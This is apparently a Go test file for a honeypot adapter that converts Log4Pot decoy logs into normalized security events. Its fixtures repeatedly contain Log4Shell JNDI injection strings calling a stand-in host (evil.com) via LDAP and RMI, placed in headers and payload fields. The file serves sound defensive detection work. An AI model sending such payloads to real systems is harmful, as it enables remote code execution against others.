package log4pot

import (
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/cicdecoy/adapters/pkg/adapter"
	"github.com/cicdecoy/adapters/pkg/checkpoint"
	"github.com/cicdecoy/adapters/pkg/schema"
)

func newTestAdapter() *Log4PotAdapter {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	return New(DefaultConfig(), adapter.Config{
		DecoyName:     "test-log4pot-01",
		DecoyTier:     3,
		SessionPrefix: "log4pot",
	}, logger)
}

func TestTranslate_ExploitAttempt(t *testing.T) {
	a := newTestAdapter()

	raw := `{"timestamp":"2026-01-15T10:30:00Z","src_ip":"192.168.1.100","src_port":45678,"dst_port":8080,"request_path":"/api/login","method":"GET","headers":{"User-Agent":"${jndi:ldap://evil.com/a}","X-Forwarded-For":"${jndi:rmi://evil.com/b}"},"payload":"${jndi:ldap://evil.com/exploit}","deobfuscated_payload":"${jndi:ldap://evil.com/exploit}","protocol":"http"}`

	event, err := a.translate([]byte(raw))
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if event == nil {
		t.Fatal("expected event, got nil")
	}

	if event.EventType != "command.exec" {
		t.Errorf("EventType = %q, want %q", event.EventType, "command.exec")
	}
	if event.Severity != "critical" {
		t.Errorf("Severity = %q, want %q", event.Severity, "critical")
	}
	if event.SourceIP != "192.168.1.100" {
		t.Errorf("SourceIP = %q, want %q", event.SourceIP, "192.168.1.100")
	}
	if event.SourcePort != 45678 {
		t.Errorf("SourcePort = %d, want %d", event.SourcePort, 45678)
	}
	if event.Source.Decoy != "test-log4pot-01" {
		t.Errorf("Source.Decoy = %q, want %q", event.Source.Decoy, "test-log4pot-01")
	}
	if event.Source.Tier != 3 {
		t.Errorf("Source.Tier = %d, want %d", event.Source.Tier, 3)
	}
	if event.Adapter.Name != "log4pot" {
		t.Errorf("Adapter.Name = %q, want %q", event.Adapter.Name, "log4pot")
	}
	if event.Data["payload"] != "${jndi:ldap://evil.com/exploit}" {
		t.Errorf("Data[payload] = %v, want %q", event.Data["payload"], "${jndi:ldap://evil.com/exploit}")
	}
	if event.Data["deobfuscated_payload"] != "${jndi:ldap://evil.com/exploit}" {
		t.Errorf("Data[deobfuscated_payload] = %v, want %q", event.Data["deobfuscated_payload"], "${jndi:ldap://evil.com/exploit}")
	}
	if event.Data["request_path"] != "/api/login" {
		t.Errorf("Data[request_path] = %v, want %q", event.Data["request_path"], "/api/login")
	}
	if event.Data["method"] != "GET" {
		t.Errorf("Data[method] = %v, want %q", event.Data["method"], "GET")
	}
	if event.Data["dst_port"] != 8080 {
		t.Errorf("Data[dst_port] = %v, want %d", event.Data["dst_port"], 8080)
	}
	if event.Data["protocol"] != "http" {
		t.Errorf("Data[protocol] = %v, want %q", event.Data["protocol"], "http")
	}
	if event.Timestamp.Year() != 2026 {
		t.Errorf("Timestamp year = %d, want 2026", event.Timestamp.Year())
	}
}

func TestTranslate_InjectionPoint(t *testing.T) {
	a := newTestAdapter()

	tests := []struct {
		name           string
		headers        map[string]string
		payload        string
		wantInjection  string
	}{
		{
			name:          "header_injection",
			headers:       map[string]string{"User-Agent": "${jndi:ldap://evil.com/a}"},
			payload:       "${jndi:ldap://evil.com/a}",
			wantInjection: "User-Agent",
		},
		{
			name:          "xforwarded_injection",
			headers:       map[string]string{"X-Forwarded-For": "${jndi:rmi://evil.com/b}", "User-Agent": "Mozilla"},
			payload:       "${jndi:rmi://evil.com/b}",
			wantInjection: "X-Forwarded-For",
		},
		{
			name:          "parameter_injection",
			headers:       map[string]string{"User-Agent": "Mozilla"},
			payload:       "${jndi:ldap://evil.com/a}",
			wantInjection: "parameter",
		},
		{
			name:          "empty_payload",
			headers:       map[string]string{},
			payload:       "",
			wantInjection: "unknown",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			le := log4potEvent{
				Timestamp:   "2026-01-15T10:30:00Z",
				SrcIP:       "10.0.0.1",
				SrcPort:     1234,
				DstPort:     8080,
				RequestPath: "/test",
				Method:      "GET",
				Headers:     tt.headers,
				Payload:     tt.payload,
				Protocol:    "http",
			}
			raw, _ := json.Marshal(le)
			event, err := a.translate(raw)
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
			if event == nil {
				t.Fatal("expected event, got nil")
			}
			got := event.Data["injection_point"]
			if got != tt.wantInjection {
				t.Errorf("injection_point = %v, want %q", got, tt.wantInjection)
			}
		})
	}
}

func TestTranslate_MalformedJSON(t *testing.T) {
	a := newTestAdapter()

	tests := []struct {
		name  string
		input string
	}{
		{"empty_string", ""},
		{"not_json", "this is not json"},
		{"partial_json", `{"timestamp": "2026-01-15T10:30:00Z"`},
		{"array", `[1, 2, 3]`},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			_, err := a.translate([]byte(tt.input))
			if err == nil {
				t.Error("expected error for malformed input")
			}
		})
	}
}

func TestTranslate_NATSSubject(t *testing.T) {
	a := newTestAdapter()

	raw := `{"timestamp":"2026-01-15T10:30:00Z","src_ip":"10.0.0.1","src_port":1234,"dst_port":8080,"request_path":"/test","method":"GET","headers":{},"payload":"${jndi:ldap://evil.com/a}","protocol":"http"}`
	event, err := a.translate([]byte(raw))
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if event == nil {
		t.Fatal("expected event, got nil")
	}
	want := "cicdecoy.decoy.events.test-log4pot-01.command.exec"
	if got := event.NATSSubject(); got != want {
		t.Errorf("NATSSubject() = %q, want %q", got, want)
	}
}

func TestName(t *testing.T) {
	a := newTestAdapter()
	if a.Name() != "log4pot" {
		t.Errorf("Name() = %q, want %q", a.Name(), "log4pot")
	}
}

func TestDefaultConfig(t *testing.T) {
	cfg := DefaultConfig()
	if cfg.LogPath != "/var/log/log4pot/log4pot.json" {
		t.Errorf("LogPath = %q, want %q", cfg.LogPath, "/var/log/log4pot/log4pot.json")
	}
}

func TestNew_DefaultSessionPrefix(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(DefaultConfig(), adapter.Config{
		DecoyName: "test",
		DecoyTier: 1,
	}, logger)
	if a.common.SessionPrefix != "log4pot" {
		t.Errorf("SessionPrefix = %q, want %q", a.common.SessionPrefix, "log4pot")
	}
}

func TestHealthCheck_NonexistentFile(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{LogPath: "/nonexistent/path/log4pot.json"}, adapter.Config{
		DecoyName: "test",
		DecoyTier: 1,
	}, logger)
	err := a.HealthCheck(context.Background())
	if err == nil {
		t.Error("expected error for nonexistent file")
	}
}

func TestStart_CheckpointWriteAndResume(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "log4pot.json")
	cpPath := filepath.Join(dir, "log4pot.ckpt")

	line1 := `{"timestamp":"2026-01-15T10:30:00Z","src_ip":"10.0.0.1","src_port":1234,"dst_port":8080,"request_path":"/api","method":"GET","headers":{"User-Agent":"${jndi:ldap://evil.com/a}"},"payload":"${jndi:ldap://evil.com/a}","deobfuscated_payload":"${jndi:ldap://evil.com/a}","protocol":"http"}` + "\n"
	line2 := `{"timestamp":"2026-01-15T10:30:05Z","src_ip":"10.0.0.2","src_port":5678,"dst_port":8080,"request_path":"/login","method":"POST","headers":{},"payload":"${jndi:rmi://evil.com/b}","deobfuscated_payload":"${jndi:rmi://evil.com/b}","protocol":"http"}` + "\n"
	os.WriteFile(logPath, []byte(line1+line2), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:        logPath,
		CheckpointPath: cpPath,
		Backfill:       true,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "log4pot",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)

	done := make(chan struct{})
	go func() {
		_ = a.Start(ctx, events)
		close(done)
	}()

	var received []schema.Event
	timeout := time.After(2 * time.Second)
	for i := 0; i < 2; i++ {
		select {
		case e := <-events:
			received = append(received, e)
		case <-timeout:
			t.Fatalf("timed out, got %d events", len(received))
		}
	}
	cancel()
	<-done

	if len(received) != 2 {
		t.Fatalf("got %d events, want 2", len(received))
	}

	offset, ok, err := checkpoint.Read(cpPath)
	if err != nil {
		t.Fatalf("read checkpoint: %v", err)
	}
	if !ok {
		t.Fatal("expected checkpoint to exist")
	}
	if offset <= 0 {
		t.Errorf("checkpoint offset = %d, want > 0", offset)
	}

	line3 := `{"timestamp":"2026-01-15T10:30:10Z","src_ip":"10.0.0.3","src_port":9999,"dst_port":8080,"request_path":"/admin","method":"GET","headers":{},"payload":"${jndi:ldap://evil.com/c}","deobfuscated_payload":"${jndi:ldap://evil.com/c}","protocol":"http"}` + "\n"
	f, _ := os.OpenFile(logPath, os.O_APPEND|os.O_WRONLY, 0644)
	f.WriteString(line3)
	f.Close()

	a2 := New(Config{
		LogPath:        logPath,
		CheckpointPath: cpPath,
		Backfill:       false,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "log4pot",
	}, logger)

	events2 := make(chan schema.Event, 10)
	ctx2, cancel2 := context.WithTimeout(context.Background(), 2*time.Second)

	done2 := make(chan struct{})
	go func() {
		_ = a2.Start(ctx2, events2)
		close(done2)
	}()

	select {
	case e := <-events2:
		if e.SourceIP != "10.0.0.3" {
			t.Errorf("resumed event IP = %q, want %q", e.SourceIP, "10.0.0.3")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for resumed event")
	}
	cancel2()
	<-done2
}

func TestStart_BackfillMode(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "log4pot.json")

	line := `{"timestamp":"2026-01-15T10:30:00Z","src_ip":"10.0.0.1","src_port":1234,"dst_port":8080,"request_path":"/test","method":"GET","headers":{},"payload":"${jndi:ldap://evil.com/a}","protocol":"http"}` + "\n"
	os.WriteFile(logPath, []byte(line), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:  logPath,
		Backfill: true,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "log4pot",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go func() {
		_ = a.Start(ctx, events)
	}()

	select {
	case e := <-events:
		if e.EventType != "command.exec" {
			t.Errorf("EventType = %q, want %q", e.EventType, "command.exec")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out")
	}
}

func TestMetrics_Counting(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "log4pot.json")

	known := `{"timestamp":"2026-01-15T10:30:00Z","src_ip":"10.0.0.1","src_port":1234,"dst_port":8080,"request_path":"/test","method":"GET","headers":{},"payload":"${jndi:ldap://evil.com/a}","protocol":"http"}` + "\n"
	os.WriteFile(logPath, []byte(known), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:  logPath,
		Backfill: true,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "log4pot",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go func() {
		_ = a.Start(ctx, events)
	}()

	select {
	case <-events:
	case <-time.After(2 * time.Second):
		t.Fatal("timed out")
	}

	time.Sleep(200 * time.Millisecond)
	cancel()

	emitted, _, errors, lastEvent := a.Metrics()
	if emitted != 1 {
		t.Errorf("eventsEmitted = %d, want 1", emitted)
	}
	if errors != 0 {
		t.Errorf("errors = %d, want 0", errors)
	}
	if lastEvent.IsZero() {
		t.Error("lastEventTime should be set")
	}
}
